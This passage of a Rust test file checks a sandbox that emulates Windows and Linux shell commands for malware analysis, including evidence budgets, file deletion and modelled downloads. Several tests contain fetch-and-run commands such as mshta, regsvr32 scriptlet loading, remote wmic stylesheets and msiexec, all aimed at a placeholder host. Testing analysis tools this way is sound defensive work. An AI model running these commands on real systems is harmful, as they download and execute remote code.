            ..AnalysisLimits::default()
        },
        "cmd.exe",
        &["/c", "dir"],
    );
    assert!(
        result
            .stdout_lines()
            .iter()
            .any(|line| line.contains("1,000 bytes free")),
        "{:?}",
        result.stdout
    );
}

#[test]
fn synchronous_child_propagates_host_limits() {
    for max_steps in [0, 1] {
        let limits = AnalysisLimits {
            max_steps,
            ..AnalysisLimits::default()
        };
        let mut runbox = Runbox::new(limits);
        let result = runbox.process_request(ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), "echo hi".into()],
            command_line: "cmd.exe /c echo hi".into(),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        });

        assert!(
            matches!(result, Err(emulator_core::HostError::StepLimit)),
            "{result:?}"
        );
        assert!(runbox.process_frames.is_empty());
    }
}

#[test]
fn synchronous_child_keeps_disk_full_as_a_process_failure() {
    let result = child_result(
        AnalysisLimits {
            max_total_virtual_file_bytes: 1,
            ..AnalysisLimits::default()
        },
        "cmd.exe",
        &["/c", r"echo hello>C:\Temp\out.txt"],
    );
    assert_eq!(result.exit_code, 1);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("disk full")));
}

#[test]
fn bash_directory_access_checks_are_forwarded_through_runbox() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_directory("/tmp/locked")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/locked", 0o400)
        .unwrap();
    runbox
        .emulate(RunboxInput::LinuxShellScript(
            "cd /tmp/locked || echo denied > /tmp/result".into(),
        ))
        .unwrap();
    assert_eq!(
        runbox.host().virtual_file("/tmp/result"),
        Some(&b"denied\n"[..])
    );
}

#[test]
fn evidence_budget_stops_bash_before_writing_redirect_or_running_another_command() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_total_evidence_bytes: 5,
        ..AnalysisLimits::default()
    });
    let result = runbox.emulate(RunboxInput::LinuxShellScript(
        "printf aGVsbG8= | base64 -d > /tmp/decoded; echo later > /tmp/later".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::Bash(bash_emulator::BashError::Host(
            emulator_core::HostError::EvidenceLimit
        )))
    ));
    assert_eq!(
        runbox.host().artifact_content(1).unwrap(),
        Some(b"hello".to_vec())
    );
    assert_eq!(runbox.host().virtual_file("/tmp/decoded"), Some(&b""[..]));
    assert!(runbox.host().virtual_file("/tmp/later").is_none());
}

#[test]
fn evidence_budget_stops_powershell_after_the_triggering_artifact() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 5,
        ..AnalysisLimits::default()
    });
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        "[Convert]::FromBase64String('aGVsbG8='); Set-Content C:\\later.txt later".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::PowerShell(
            powershell_emulator::PowerShellError::Host(emulator_core::HostError::EvidenceLimit)
        ))
    ));
    assert_eq!(
        runbox.host().artifact_content(1).unwrap(),
        Some(b"hello".to_vec())
    );
    assert!(runbox.host().virtual_file(r"C:\later.txt").is_none());
}

#[test]
fn powershell_cannot_catch_evidence_exhaustion_and_continue() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 5,
        ..AnalysisLimits::default()
    });
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        "try { [Convert]::FromBase64String('aGVsbG8=') } catch { Set-Content C:\\catch.txt caught } finally { Set-Content C:\\finally.txt finished }".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::PowerShell(
            powershell_emulator::PowerShellError::Host(emulator_core::HostError::EvidenceLimit)
        ))
    ));
    assert_eq!(
        runbox.host().artifact_content(1).unwrap(),
        Some(b"hello".to_vec())
    );
    assert!(runbox.host().virtual_file(r"C:\catch.txt").is_none());
    assert!(runbox.host().virtual_file(r"C:\finally.txt").is_none());
}

#[test]
fn synchronous_child_propagates_evidence_limit_and_keeps_causal_evidence() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 5,
        ..AnalysisLimits::default()
    });
    let result = runbox.process_request(ProcessIntent {
        program: "powershell.exe".into(),
        args: vec![
            "-c".into(),
            "[Convert]::FromBase64String('aGVsbG8=')".into(),
        ],
        command_line: "powershell.exe -c [Convert]::FromBase64String('aGVsbG8=')".into(),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: String::new(),
        causes: Vec::new(),
    });

    assert!(matches!(
        result,
        Err(emulator_core::HostError::EvidenceLimit)
    ));
    assert_eq!(
        runbox.host().artifact_content(1).unwrap(),
        Some(b"hello".to_vec())
    );
    assert!(runbox.host().snapshot().causal_edges.iter().any(|edge| {
        matches!(edge.to, emulator_core::CausalEntity::Artifact { id: 1 })
            && matches!(edge.from, emulator_core::CausalEntity::Process { .. })
    }));
    assert!(runbox.process_frames.is_empty());
}

#[test]
fn network_artifact_keeps_its_source_when_evidence_budget_fills() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 5,
        ..AnalysisLimits::default()
    });
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/stage.hta",
        NetworkResponse::text("hello"),
    );
    let result = runbox.emulate(RunboxInput::RawCommand(
        "mshta.exe https://example.invalid/stage.hta".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::Host(
            emulator_core::HostError::EvidenceLimit
        ))
    ));
    assert_eq!(
        runbox.host().artifact_content(1).unwrap(),
        Some(b"hello".to_vec())
    );
    assert!(runbox.host().snapshot().causal_edges.iter().any(|edge| {
        matches!(
            edge.from,
            emulator_core::CausalEntity::NetworkActivity { id: 1 }
        ) && matches!(edge.to, emulator_core::CausalEntity::Artifact { id: 1 })
            && edge.relation == emulator_core::CausalRelation::Downloaded
    }));
}

#[test]
fn deleting_files_stops_bash_when_evidence_budget_fills() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_total_evidence_bytes: 2,
        ..AnalysisLimits::default()
    });
    runbox.host_mut().add_virtual_file("/tmp/a", b"aa").unwrap();
    runbox.host_mut().add_virtual_file("/tmp/b", b"bb").unwrap();
    let result = runbox.emulate(RunboxInput::LinuxShellScript(
        "rm /tmp/a /tmp/b; echo later > /tmp/later".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::Bash(bash_emulator::BashError::Host(
            emulator_core::HostError::EvidenceLimit
        )))
    ));
    assert_eq!(
        runbox.host().deleted_file_content(1).unwrap(),
        Some(b"aa".to_vec())
    );
    assert!(runbox.host().virtual_file("/tmp/a").is_none());
    assert_eq!(runbox.host().virtual_file("/tmp/b"), Some(b"bb".as_slice()));
    assert!(runbox.host().virtual_file("/tmp/later").is_none());
}

#[test]
fn deleting_files_stops_cmd_when_evidence_budget_fills() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 2,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\evidence\a.txt", b"aa")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\evidence\b.txt", b"bb")
        .unwrap();
    let result = runbox.emulate(RunboxInput::RawCommand(
        r"cmd.exe /c del C:\evidence\*.txt & echo later>C:\later.txt".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::Cmd(cmd_emulator::CmdError::Host(
            emulator_core::HostError::EvidenceLimit
        )))
    ));
    assert_eq!(
        runbox.host().deleted_file_content(1).unwrap(),
        Some(b"aa".to_vec())
    );
    assert!(runbox.host().virtual_file(r"C:\evidence\a.txt").is_none());
    assert_eq!(
        runbox.host().virtual_file(r"C:\evidence\b.txt"),
        Some(b"bb".as_slice())
    );
    assert!(runbox.host().virtual_file(r"C:\later.txt").is_none());
}

#[test]
fn recursive_delete_stops_powershell_when_evidence_budget_fills() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 2,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\evidence\a.txt", b"aa")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\evidence\b.txt", b"bb")
        .unwrap();
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        r"Remove-Item C:\evidence -Recurse; Set-Content C:\later.txt later".into(),
    ));

    assert!(matches!(
        result,
        Err(crate::RunboxError::PowerShell(
            powershell_emulator::PowerShellError::Host(emulator_core::HostError::EvidenceLimit)
        ))
    ));
    assert_eq!(
        runbox.host().deleted_file_content(1).unwrap(),
        Some(b"aa".to_vec())
    );
    assert!(runbox.host().virtual_file(r"C:\evidence\a.txt").is_none());
    assert_eq!(
        runbox.host().virtual_file(r"C:\evidence\b.txt"),
        Some(b"bb".as_slice())
    );
    assert!(runbox.host().virtual_file(r"C:\later.txt").is_none());
}

#[test]
fn deleting_files_stops_windows_script_when_evidence_budget_fills() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 2,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\a.txt", b"aa")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\b.txt", b"bb")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(
            r"C:\test.js",
            br#"var fso = new ActiveXObject("Scripting.FileSystemObject"); fso.DeleteFile("C:\\a.txt"); fso.DeleteFile("C:\\b.txt");"#,
        )
        .unwrap();
    let result = runbox.emulate(RunboxInput::RawCommand(r"wscript.exe C:\test.js".into()));

    assert!(matches!(
        result,
        Err(crate::RunboxError::WindowsScript(
            windows_script_emulator::ScriptError::Host(emulator_core::HostError::EvidenceLimit)
        ))
    ));
    assert_eq!(
        runbox.host().deleted_file_content(1).unwrap(),
        Some(b"aa".to_vec())
    );
    assert_eq!(
        runbox.host().virtual_file(r"C:\b.txt"),
        Some(b"bb".as_slice())
    );
}

#[test]
fn moving_a_file_does_not_consume_deleted_file_evidence_budget() {
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_total_evidence_bytes: 1,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file("/tmp/a", b"abc")
        .unwrap();
    let result = runbox.emulate(RunboxInput::LinuxShellScript(
        "mv /tmp/a /tmp/b; echo done > /tmp/result".into(),
    ));

    assert!(result.is_ok(), "{result:?}");
    assert!(runbox.host().virtual_file("/tmp/a").is_none());
    assert_eq!(
        runbox.host().virtual_file("/tmp/b"),
        Some(b"abc".as_slice())
    );
    assert!(runbox.host().virtual_file("/tmp/result").is_some());
    assert!(runbox.host().deleted_files().is_empty());
}

#[test]
fn moving_a_file_does_not_require_spare_virtual_disk_capacity() {
    let limits = AnalysisLimits {
        max_virtual_files: 1,
        max_total_virtual_file_bytes: 3,
        ..AnalysisLimits::default()
    };
    let mut runbox = Runbox::new_linux(limits);
    runbox
        .host_mut()
        .add_virtual_file("/tmp/a", b"abc")
        .unwrap();
    let result = runbox.emulate(RunboxInput::LinuxShellScript("mv /tmp/a /tmp/b".into()));

    assert!(result.is_ok(), "{result:?}");
    assert_eq!(
        runbox.host().virtual_file("/tmp/b"),
        Some(b"abc".as_slice())
    );
    assert!(runbox.host().virtual_file("/tmp/a").is_none());
    assert!(runbox.host().deleted_files().is_empty());
}

#[test]
fn windows_moves_do_not_consume_deleted_file_evidence_budget() {
    let cases = [
        (r"cmd.exe /c move C:\a.txt C:\b.txt", r"C:\b.txt"),
        (
            r"cmd.exe /c mkdir C:\dest & move C:\a.txt C:\dest",
            r"C:\dest\a.txt",
        ),
        (r"cmd.exe /c ren C:\a.txt b.txt", r"C:\b.txt"),
    ];
    for (command, destination) in cases {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_total_evidence_bytes: 1,
            max_virtual_files: 1,
            max_total_virtual_file_bytes: 3,
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\a.txt", b"abc")
            .unwrap();
        let result = runbox.emulate(RunboxInput::RawCommand(command.into()));
        assert!(result.is_ok(), "{command}: {result:?}");
        assert!(
            runbox.host().virtual_file(r"C:\a.txt").is_none(),
            "{command}: {result:?}"
        );
        assert_eq!(
            runbox.host().virtual_file(destination),
            Some(b"abc".as_slice()),
            "{command}"
        );
        assert!(runbox.host().deleted_files().is_empty(), "{command}");
    }

    for command in [
        r"Move-Item 'C:\a.txt' 'C:\b.txt'",
        r"Rename-Item 'C:\a.txt' 'b.txt'",
        r"[System.IO.File]::Move('C:\a.txt', 'C:\b.txt')",
    ] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_total_evidence_bytes: 1,
            max_virtual_files: 1,
            max_total_virtual_file_bytes: 3,
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\a.txt", b"abc")
            .unwrap();
        let result = runbox.emulate(RunboxInput::PowerShellScript(command.into()));
        assert!(result.is_ok(), "{command}: {result:?}");
        assert!(
            runbox.host().virtual_file(r"C:\a.txt").is_none(),
            "{command}: {result:?}"
        );
        assert_eq!(
            runbox.host().virtual_file(r"C:\b.txt"),
            Some(b"abc".as_slice()),
            "{command}"
        );
        assert!(runbox.host().deleted_files().is_empty(), "{command}");
    }
}

#[test]
fn moving_a_directory_does_not_consume_deleted_file_evidence_budget() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 1,
        max_virtual_files: 1,
        max_total_virtual_file_bytes: 3,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\source\sub\a.txt", b"abc")
        .unwrap();
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        r"Move-Item 'C:\source' 'C:\dest' -Recurse".into(),
    ));
    assert!(result.is_ok(), "{result:?}");
    assert!(runbox.host().virtual_file(r"C:\source\sub\a.txt").is_none());
    assert_eq!(
        runbox.host().virtual_file(r"C:\dest\sub\a.txt"),
        Some(b"abc".as_slice())
    );
    assert!(runbox.host().deleted_files().is_empty());
}

#[test]
fn directory_traversal_limit_stops_before_moving_files() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_virtual_files: 2,
        max_loop_iterations: 1,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\source\sub\a.txt", b"abc")
        .unwrap();
    let result = runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Move-Item 'C:\source' 'C:\dest' -Recurse".into(),
        ))
        .unwrap();
    assert!(result.snapshot.limits_reached > 0);
    assert_eq!(
        runbox.host().virtual_file(r"C:\source\sub\a.txt"),
        Some(b"abc".as_slice())
    );
    assert!(runbox.host().virtual_file(r"C:\dest\sub\a.txt").is_none());
}

#[test]
fn limited_recursive_file_moves_report_partial_and_keep_source_directory() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_virtual_files: 3,
        max_loop_iterations: 1,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\a", b"a")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\b", b"b")
        .unwrap();
    let result = runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Move-Item 'C:\src' 'C:\dest' -Recurse".into(),
        ))
        .unwrap();
    assert!(result.snapshot.limits_reached > 0);
    assert!(runbox.host().directory_exists(r"C:\src"));
    assert_eq!(
        runbox.host().virtual_file(r"C:\src\b"),
        Some(b"b".as_slice())
    );
    assert!(runbox.host().deleted_files().is_empty());
}

#[test]
fn recursive_move_works_with_a_full_virtual_disk() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_virtual_files: 2,
        max_total_virtual_file_bytes: 6,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\a", b"abc")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\sub\b", b"xyz")
        .unwrap();
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        r"Move-Item 'C:\src' 'C:\dest' -Recurse".into(),
    ));
    assert!(result.is_ok(), "{result:?}");
    assert!(runbox.host().virtual_file(r"C:\src\a").is_none());
    assert!(runbox.host().virtual_file(r"C:\src\sub\b").is_none());
    assert_eq!(
        runbox.host().virtual_file(r"C:\dest\a"),
        Some(b"abc".as_slice())
    );
    assert_eq!(
        runbox.host().virtual_file(r"C:\dest\sub\b"),
        Some(b"xyz".as_slice())
    );
}

#[test]
fn recursive_move_into_its_own_subtree_preserves_existing_files() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\a", b"first")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\sub\src\a", b"second")
        .unwrap();
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        r"Move-Item 'C:\src' 'C:\src\sub' -Recurse".into(),
    ));
    assert!(result.is_err());
    assert_eq!(
        runbox.host().virtual_file(r"C:\src\a"),
        Some(b"first".as_slice())
    );
    assert_eq!(
        runbox.host().virtual_file(r"C:\src\sub\src\a"),
        Some(b"second".as_slice())
    );
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        r"Move-Item 'C:\src' 'C:\src-other' -Recurse".into(),
    ));
    assert!(result.is_ok(), "{result:?}");
    assert_eq!(
        runbox.host().virtual_file(r"C:\src-other\a"),
        Some(b"first".as_slice())
    );
}

#[test]
fn windows_script_move_does_not_consume_deleted_file_evidence_budget() {
    let script = br#"var fso = new ActiveXObject("Scripting.FileSystemObject"); fso.MoveFile("C:\\a.txt", "C:\\b.txt");"#;
    let mut runbox = Runbox::new(AnalysisLimits {
        max_total_evidence_bytes: 1,
        max_virtual_files: 2,
        max_total_virtual_file_bytes: script.len() + 3,
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\a.txt", b"abc")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\test.js", script)
        .unwrap();
    let result = runbox.emulate(RunboxInput::RawCommand(r"wscript.exe C:\test.js".into()));
    assert!(result.is_ok(), "{result:?}");
    assert!(runbox.host().virtual_file(r"C:\a.txt").is_none());
    assert_eq!(
        runbox.host().virtual_file(r"C:\b.txt"),
        Some(b"abc".as_slice())
    );
    assert!(runbox.host().deleted_files().is_empty());
}

/// Program, arguments, expected stdout, expected stderr, expected exit code.
type ChildCase<'a> = (&'a str, &'a [&'a str], &'a [&'a str], &'a [&'a str], i32);

#[test]
fn child_process_results_do_not_depend_on_tracing() {
    let cases: [ChildCase<'_>; 4] = [
        ("cmd.exe", &["/c", "echo hi| findstr hi"], &["hi"], &[], 0),
        ("cmd.exe", &["/c", "echo hi| findstr nope"], &[], &[], 1),
        (
            "cmd.exe",
            &["/c", "echo one& powershell -c Write-Output two"],
            &["one", "two"],
            &[],
            0,
        ),
        (
            "missing-tool.exe",
            &[],
            &[],
            &["unsupported executable: missing-tool.exe"],
            1,
        ),
    ];
    for max_trace_events in [0, 1, AnalysisLimits::default().max_trace_events] {
        for (program, args, stdout, stderr, exit_code) in cases {
            let limits = AnalysisLimits {
                max_trace_events,
                ..AnalysisLimits::default()
            };
            let result = child_result(limits, program, args);
            let context = format!("{program} {args:?} at trace cap {max_trace_events}");
            assert_eq!(result.stdout_lines(), stdout, "{context}");
            assert_eq!(result.stderr_lines(), stderr, "{context}");
            assert_eq!(result.exit_code, exit_code, "{context}");
        }
    }
}

#[test]
fn long_multilingual_command_previews_end_on_character_boundaries() {
    // "é" is two bytes, so a 2,048-byte preview would split a character.
    let text = format!("a{}語ok", "é".repeat(1_100));
    let command = format!(r"cmd.exe /c echo {text}>C:\Temp\multi.txt");
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(command.clone()))
        .unwrap();

    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\multi.txt")
            && file
                .text
                .as_deref()
                .is_some_and(|stored| stored.trim_end() == text)
    }));
    let preview = result
        .snapshot
        .trace
        .iter()
        .find(|event| event.kind == EventKind::Input)
        .and_then(|event| event.data.get("command"))
        .unwrap();
    let kept = preview.strip_suffix("...").unwrap();
    assert!(kept.len() <= 2_048);
    assert!(command.starts_with(kept));
}

#[test]
fn copy_utilities_respect_directory_boundaries_and_relative_paths() {
    let mut runbox = Runbox::default();
    for (path, content) in [
        (r"C:\Src\top.txt", "top"),
        (r"C:\Src\a\same.txt", "one"),
        (r"C:\Src\b\same.txt", "two"),
        (r"C:\Src-old\leak.txt", "leak"),
    ] {
        runbox
            .host_mut()
            .write_file(path, content.as_bytes(), false, Engine::Runbox, 0)
            .unwrap();
    }

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "xcopy C:\Src C:\Deep /S /I & robocopy C:\Src C:\Flat""#.into(),
        ))
        .unwrap();

    let files = result
        .snapshot
        .virtual_files
        .iter()
        .filter_map(|file| Some((file.path.as_str(), file.text.as_deref()?)))
        .filter(|(path, _)| path.starts_with(r"c:\deep") || path.starts_with(r"c:\flat"))
        .collect::<BTreeMap<_, _>>();
    assert_eq!(
        files,
        BTreeMap::from([
            (r"c:\deep\a\same.txt", "one"),
            (r"c:\deep\b\same.txt", "two"),
            (r"c:\deep\top.txt", "top"),
            (r"c:\flat\top.txt", "top"),
        ])
    );
}

#[test]
fn relative_script_launches_resolve_from_the_callers_directory() {
    let mut runbox = Runbox::default();
    for (path, content) in [
        (r"C:\Work\stage.cmd", "@echo off\r\necho batch=%~f0\r\n"),
        (r"C:\Work\stage.ps1", "Write-Output 'powershell=ok'"),
        (r"C:\Work\stage.js", "WScript.Echo('jscript=ok');"),
        (r"C:\Work\stage.sh", "echo bash=$0"),
    ] {
        runbox
            .host_mut()
            .write_file(path, content.as_bytes(), false, Engine::Runbox, 0)
            .unwrap();
    }

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "cd C:\Work & stage.cmd & powershell -File stage.ps1 & cscript //nologo stage.js & bash stage.sh""#
                .into(),
        ))
        .unwrap();

    let outputs = result
        .snapshot
        .trace
        .iter()
        .filter(|event| event.kind == EventKind::Output)
        .map(|event| event.message.as_str())
        .collect::<Vec<_>>();
    for expected in [
        r"batch=C:\Work\stage.cmd",
        "powershell=ok",
        "jscript=ok",
        r"bash=C:\Work\stage.sh",
    ] {
        assert!(
            outputs.contains(&expected),
            "missing {expected} in {outputs:?}"
        );
    }
    assert!(!result
        .snapshot
        .trace
        .iter()
        .any(|event| event.message.contains("absent from the virtual filesystem")));
}
#[test]
fn powershell_can_use_a_virtual_network_responder() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .set_network_responder(|request: &emulator_core::NetworkRequest| {
            assert_eq!(request.method, "POST");
            assert_eq!(request.body, b"hello");
            Ok(Some(emulator_core::NetworkResponse::text("virtual reply")))
        });
    let result = runbox.emulate(RunboxInput::PowerShellScript(
        "$r = Invoke-WebRequest 'https://example.invalid/reply' -Method POST -Body 'hello'; Set-Content C:\\reply.txt $r.Content -NoNewline".into(),
    )).unwrap();
    assert_eq!(
        runbox.host().virtual_file(r"C:\reply.txt"),
        Some(b"virtual reply".as_slice())
    );
    assert_eq!(
        result.snapshot.network_activity[0].outcome,
        emulator_core::NetworkOutcome::Responded
    );
}
#[test]
fn unavailable_network_responses_fail_modeled_downloaders() {
    for max_trace_events in [0, 100] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_trace_events,
            ..AnalysisLimits::default()
        });
        for (program, args) in [
            (
                "curl",
                vec!["-o", r"C:\out.txt", "https://example.invalid/a"],
            ),
            ("wget", vec!["https://example.invalid/b"]),
            ("finger", vec!["test@example.invalid"]),
        ] {
            let result = runbox
                .process_request(ProcessIntent {
                    program: program.into(),
                    args: args.iter().map(|arg| (*arg).into()).collect(),
                    command_line: format!("{program} {}", args.join(" ")),
                    origin: "test".into(),
                    depth: 0,
                    stdin: Vec::new(),
                    current_directory: String::new(),
                    causes: Vec::new(),
                })
                .unwrap()
                .unwrap();
            assert_ne!(result.exit_code, 0, "{program} reported success");
            assert!(!result.stderr.is_empty(), "{program} omitted its error");
        }

        assert!(runbox.host().virtual_file(r"C:\out.txt").is_none());
        let command = "curl https://example.invalid/a && echo should-not-run";
        let result = runbox
            .process_request(ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), command.into()],
                command_line: format!("cmd.exe /c {command}"),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: String::new(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_ne!(result.exit_code, 0);
        assert!(result.stdout.is_empty());
    }
}

#[test]
fn bitsadmin_reports_failure_when_a_transfer_has_no_response() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "bitsadmin.exe".into(),
            args: vec![
                "/transfer".into(),
                "job".into(),
                "https://example.invalid/file".into(),
                r"C:\file".into(),
            ],
            command_line: r"bitsadmin.exe /transfer job https://example.invalid/file C:\file"
                .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().virtual_file(r"C:\file").is_none());
}
#[test]
fn powershell_child_preserves_error_stream_without_trace() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_trace_events: 0,
        ..AnalysisLimits::default()
    });
    let result = runbox
        .process_request(ProcessIntent {
            program: "powershell.exe".into(),
            args: vec![
                "-Command".into(),
                "Write-Error 'failure'; Write-Output 'after'".into(),
            ],
            command_line: "powershell.exe -Command Write-Error failure".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["after"]);
    assert_eq!(result.stderr_lines(), ["failure"]);
}
#[test]
fn remote_mshta_reports_unavailable_document() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "mshta.exe".into(),
            args: vec!["https://example.invalid/page.hta".into()],
            command_line: "mshta.exe https://example.invalid/page.hta".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn remote_wmic_reports_unavailable_stylesheet_without_claiming_retrieval() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "wmic.exe".into(),
            args: vec![
                "os".into(),
                "get".into(),
                "name".into(),
                "/format:https://example.invalid/a.xsl".into(),
            ],
            command_line: "wmic.exe os get name /format:https://example.invalid/a.xsl".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(!runbox
        .host()
        .snapshot()
        .trace
        .iter()
        .any(|event| event.message.contains("was retrieved")));
}
#[test]
fn remote_msiexec_reports_unavailable_package() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "msiexec.exe".into(),
            args: vec!["/i".into(), "https://example.invalid/a.msi".into()],
            command_line: "msiexec.exe /i https://example.invalid/a.msi".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn remote_regsvr32_reports_unavailable_scriptlet() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "regsvr32.exe".into(),
            args: vec![
                "/s".into(),
                "/n".into(),
                "/u".into(),
                "/i:https://example.invalid/a.sct".into(),
                "scrobj.dll".into(),
            ],
            command_line: "regsvr32.exe /s /n /u /i:https://example.invalid/a.sct scrobj.dll"
                .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(!result.stderr.is_empty());
}
#[test]
fn wget_reports_http_error_without_writing_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/missing",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "wget.exe".into(),
            args: vec![
                "https://example.invalid/missing".into(),
                "-O".into(),
                "C:\\Temp\\missing".into(),
            ],
            command_line: "wget.exe https://example.invalid/missing -O C:\\Temp\\missing".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 8);
    assert!(!result.stderr.is_empty());
    assert!(runbox.host().virtual_file(r"C:\Temp\missing").is_none());
}
#[test]
fn remote_msiexec_does_not_install_http_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.msi",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "msiexec.exe".into(),
            args: vec!["/i".into(), "https://example.invalid/a.msi".into()],
            command_line: "msiexec.exe /i https://example.invalid/a.msi".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
